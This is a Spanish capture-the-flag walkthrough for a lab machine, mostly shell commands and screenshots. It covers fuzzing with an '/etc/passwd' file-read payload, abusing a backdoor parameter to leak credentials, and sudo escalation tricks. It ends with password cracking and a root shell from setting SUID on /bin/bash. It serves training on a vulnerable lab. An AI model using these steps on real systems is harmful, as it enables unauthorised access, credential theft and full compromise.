# CTF-ROCKSTARS
Solutions de machines CTF

---

<img width="1101" height="345" alt="image" src="https://github.com/user-attachments/assets/57e0c412-3d1a-4fef-b988-e789b1b04727" />

---

# Reconocimiento
---

# Testeo de hosts

```
</> bash
nmap -sn <192.168.10.0/24
```

---

# Comando Ping

```
</> bash
ping -c 1 192.168.10.21
```

<img width="504" height="117" alt="image" src="https://github.com/user-attachments/assets/126be656-0047-405c-ad4b-df085080bbd4" />

---

# Reconocimiento de puertos y servicios

```
</> bash
nmap -sS -sC -sV -p- --open --min-rate 5000 -vvv -n -Pn 192.168.10.21
```

<img width="772" height="230" alt="image" src="https://github.com/user-attachments/assets/abfbe2ec-9743-4b72-9a26-5f41e4a2f6d3" />

---

# Análisis de Vulnerabilidades
---

# Fuzing Web

- Feroxbuster

```
</> bash
feroxbuster --url http://192.168.10.21 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak,zip
```

<img width="668" height="501" alt="image" src="https://github.com/user-attachments/assets/f42b5119-1c9a-4d4a-ba02-30ca797a5edc" />

---

- Wfuzz

```
</> bash
 wfuzz -w /usr/share/wordlists/dirb/common.txt -u "http://192.168.10.21/index.php" -d "FUZZ=/etc/passwd" --hc 404 --hh 19
```

<img width="673" height="372" alt="image" src="https://github.com/user-attachments/assets/84767980-4f22-468c-b866-5e19dd1586f8" />

---

# Analisis de directorios en la Web

```
</> Firefox
http://192.168.10.21/index.php
```

<img width="673" height="128" alt="image" src="https://github.com/user-attachments/assets/35ad7b4a-2418-4a34-b712-b3ece33cbbca" />

---

# Explotación
---

# Payload Backdoor

```
</> bash
curl -XPOST 192.168.10.21/index.php -d "backdoor=/var/www/html/db.php"
```

<img width="657" height="99" alt="image" src="https://github.com/user-attachments/assets/62a02da8-2a9a-42ef-87cd-4e5d0ca08f0f" />

Aqui tenemos un usuario y una contraseña, y podemos ir al puerto 22 ssh y explotarlo.

---

# Puerto 22 ssh explotación

```
</> bash
ssh shark@192.168.10.21
```

<img width="655" height="518" alt="Captura de pantalla 2026-05-25 204959" src="https://github.com/user-attachments/assets/a527d87c-3c79-4361-a592-f10da2c098a0" />

Aquí con ls tenemos un fichero bof
Ya dentro del usuario en ssh vamos a escalar de privilegios

---

# Escalada de Privilegios
---

- Shark    ssh

```
</> bash
sudo -l

file bof

echo "bash" > bof

sudo -u wvverez /home/shark/bof
```

<img width="667" height="288" alt="image" src="https://github.com/user-attachments/assets/e90d923d-31f4-43ec-a8d6-0fe7b41db809" />

Aqui ya dejamos de ser shark y nos convertimos en wvverez

---

- Wvverez

```
</> bash
cd /home

ls

cd wvverez/

ls
```

<img width="355" height="49" alt="image" src="https://github.com/user-attachments/assets/181a8f1f-3748-4d83-afdb-37a8f76aa92e" />

<img width="412" height="48" alt="image" src="https://github.com/user-attachments/assets/64795414-f792-4308-8258-dc2519d04ed0" />

---

- Archivo rubiales.zip

```
</> bash
unzip rubiales.zip
```

<img width="433" height="97" alt="image" src="https://github.com/user-attachments/assets/b7119c68-768e-4d02-884d-94438b5a9261" />

Aqui hicimos unzip al zip y nos pide contraseña

---

- Servidor http

```
</> bash
python3 -m http.server
```

<img width="574" height="48" alt="image" src="https://github.com/user-attachments/assets/5a2229e3-2a66-4428-ba61-ac6b87791245" />

Aqui montamos un servidor para poder llevar el zip a la maquina atacante

---

- Curl y establecemos comunicación

```
</> bash
curl -O http://192.168.10.21:8000/rubiales.zip
```

<img width="659" height="68" alt="image" src="https://github.com/user-attachments/assets/1353612b-b847-4541-b54b-e78b64a4f2c5" />

Aqui curl establece la conexión y baja el zip a la maquina atacante y hacer fuerza bruta

---

- Descomprimir el zip a .txt

```
</> bash
zip2john rubiales.zip > hashr.txt
```

<img width="657" height="50" alt="image" src="https://github.com/user-attachments/assets/5e5a1e57-7432-45e8-a774-9216bd325059" />

---

# Fuerza Bruta John

```
</> bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashr.txt
```

<img width="658" height="163" alt="image" src="https://github.com/user-attachments/assets/eb87fc61-f7d0-4cd2-a4b7-ccf52fd35df2" />

Aqui con la contraseña de rubiales.zip procedemos a ver que contiene password.txt

---

# Hackeo al zip

```
</> bash
unzip rubiales.zip

cat passwords.txt
```

<img width="415" height="275" alt="image" src="https://github.com/user-attachments/assets/1569a5c3-c6b3-4b09-9cec-86b0528a8d46" />

Aqui ya al tener esta lista de contaseñas vamos a ver otro usuario

---

- Loseey  ssh

```
</> bash
ssh loseey@192.168.10.21
```
<img width="656" height="390" alt="image" src="https://github.com/user-attachments/assets/a8efe83e-d973-4e65-ac79-8c33f4c442d9" />

---

```
</> bash
sudo -l

rm rubiales.py

touch rubiales.py

nano rubiales.py

cat rubiales.py

sudo -u username3 /usr/bin/python3 /home/loseey/rubiales.py
```

<img width="663" height="387" alt="image" src="https://github.com/user-attachments/assets/e1941f12-8cde-4672-97d7-e3989a6ae29c" />

Aqui dejamos de ser usuario loseey y escalamos al usuario username3

---

- Username3 ssh

```
</> bash
cd /home

cd username3/

ls

cat user.txt
```

<img width="462" height="67" alt="image" src="https://github.com/user-attachments/assets/102f0980-af4a-4a4d-9b24-033998861828" />

Aqui ya tenemos la bandera de user.txt que esta dentro del usuario username3

---

# Post-Explotación y nos convertimos en root

- Username3   ssh

```
</> bash
sudo -l

sudo /usr/bin/bsh

bsh % Runtime.getRuntime().exec("chmod u+s /bin/bash");

bsh % exit()

bash -p

cat /root/root.txt
```

Aqui debemos colocar la linea de comando despues de bsh % en ambos casos

<img width="669" height="322" alt="image" src="https://github.com/user-attachments/assets/0da10bfa-b467-4c79-a1f4-28f94a2f86b5" />

---

---
# GRACIAS MAQUINA CULMINADA UN POCO FUERTE, PERO PARA ESO ESTAMOS PARA CUMPLIR LOS RETOS DE LOS LAB.
---
